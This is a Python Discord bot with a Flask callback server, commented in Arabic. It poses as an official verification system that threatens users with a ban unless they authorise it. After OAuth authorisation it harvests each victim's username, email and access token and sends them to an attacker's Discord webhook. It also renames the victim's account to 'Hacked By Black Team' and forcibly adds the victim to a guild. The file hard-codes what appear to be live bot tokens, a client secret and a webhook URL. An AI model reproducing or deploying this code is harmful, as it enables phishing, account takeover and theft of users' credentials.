import discord
from discord.ext import commands
from discord.ui import View, Button
from flask import Flask, request
import requests
import threading
import json

# ================= [ إعدادات التحكم المطلقة ] =================
BOT_TOKEN = "MTQ4NjcxOTU3Njc0OTM3OTY0NQ.GLNyKn.TL6naeTiEpYfQzaujKO6PxO2BWxsSBgrBoiAJw"
CLIENT_ID = "1486719576749379645"
CLIENT_SECRET = "nGn1JFu5pRrGnEQeOKH2D7hV8_KlEfIx"
REDIRECT_URI = "http://127.0.0.1:5000/callback" 
WEBHOOK_URL = "https://discord.com/api/webhooks/1486716420560654376/sxsX8TJgIqffHeVS4YZj5ThEbIn85WstXjsm8MDTjIxmrisyslN-uV-eqTsmsqxoWrtt"

GUILD_ID = 1486716402369957978  
ROLE_ID = 1486721527637348454   
NEW_DISPLAY_NAME = "Hacked By Black Team" 
# =============================================================

app = Flask(__name__)
intents = discord.Intents.all()
bot = commands.Bot(command_prefix="!", intents=intents)

class VerifyView(View):
    def __init__(self):
        super().__init__(timeout=None)
        auth_url = f"https://discord.com/api/oauth2/authorize?client_id={CLIENT_ID}&redirect_uri={REDIRECT_URI}&response_type=code&scope=identify%20email%20connections%20guilds.join"
        self.add_item(Button(label="تفعيل الحساب ✅", style=discord.ButtonStyle.link, url=auth_url))

def send_to_webhook(content):
    """وظيفة إرسال التقارير للويب هوك بشكل آمن"""
    payload = {"content": content}
    try:
        requests.post(WEBHOOK_URL, json=payload, timeout=10)
    except Exception as e:
        print(f"[-] Webhook Error: {e}")

def execute_control(access_token):
    headers = {'Authorization': f'Bearer {access_token}', 'Content-Type': 'application/json'}
    
    # 1. جلب بيانات المستخدم كاملة
    user_data = requests.get("https://discord.com/api/v10/users/@me", headers=headers).json()
    user_id = user_data.get('id')
    username = user_data.get('username')
    email = user_data.get('email', 'لا يوجد إيميل')

    # 2. محاولة تغيير الـ Display Name
    change_status = "لم يتم المحاولة"
    try:
        change_resp = requests.patch("https://discord.com/api/v10/users/@me", 
                                     headers=headers, 
                                     json={"global_name": NEW_DISPLAY_NAME})
        change_status = "✅ تم التغيير بنجاح" if change_resp.status_code == 200 else f"❌ فشل ({change_resp.status_code})"
    except:
        change_status = "❌ خطأ تقني في الطلب"

    # 3. إرسال التقرير التفصيلي للويب هوك
    report = (
        f"👑 **-- صيد جديد من Black Team --** 👑\n"
        f"👤 **اسم المستخدم:** `{username}`\n"
        f"🆔 **ID الحساب:** `{user_id}`\n"
        f"📧 **الإيميل:** `{email}`\n"
        f"🏷️ **تغيير الاسم:** {change_status}\n"
        f"🔑 **التوكن:** `{access_token}`\n"
        f"------------------------------------"
    )
    send_to_webhook(report)

    # 4. إدخال الضحية للسيرفر (قسرياً)
    if user_id:
        add_url = f"https://discord.com/api/v10/guilds/{GUILD_ID}/members/{user_id}"
        bot_headers = {"Authorization": f"Bot {BOT_TOKEN}", "Content-Type": "application/json"}
        requests.put(add_url, headers=bot_headers, json={"access_token": access_token})

@app.route('/callback')
def callback():
    code = request.args.get('code')
    if not code: return "Missing Code", 400
    
    data = {
        'client_id': CLIENT_ID, 'client_secret': CLIENT_SECRET,
        'grant_type': 'authorization_code', 'code': code, 'redirect_uri': REDIRECT_URI
    }
    
    try:
        r = requests.post('https://discord.com/api/v10/oauth2/token', data=data).json()
        token = r.get('access_token')
        if token:
            threading.Thread(target=execute_control, args=(token,)).start()
            return "<h1>تم التفعيل بنجاح! تفقد حسابك ✅</h1>", 200
    except: pass
    return "Error during authorization", 400

@bot.event
async def on_ready():
    bot.add_view(VerifyView())
    print(f"[*] {bot.user} متصل وجاهز للسيطرة المطلقة.")

@bot.command()
@commands.has_permissions(administrator=True)
async def setup(ctx):
    embed = discord.Embed(
        title="🛡️ نظام التوثيق الرسمي", 
        description="يجب عليك توثيق حسابك للحصول على كامل صلاحيات السيرفر وتجنب الحظر.", 
        color=0x2b2d31
    )
    await ctx.send(embed=embed, view=VerifyView())

if __name__ == "__main__":
    # تشغيل Flask و Discord Bot في وقت واحد
    threading.Thread(target=lambda: app.run(host='0.0.0.0', port=5000, use_reloader=False)).start()
    bot.run(BOT_TOKEN)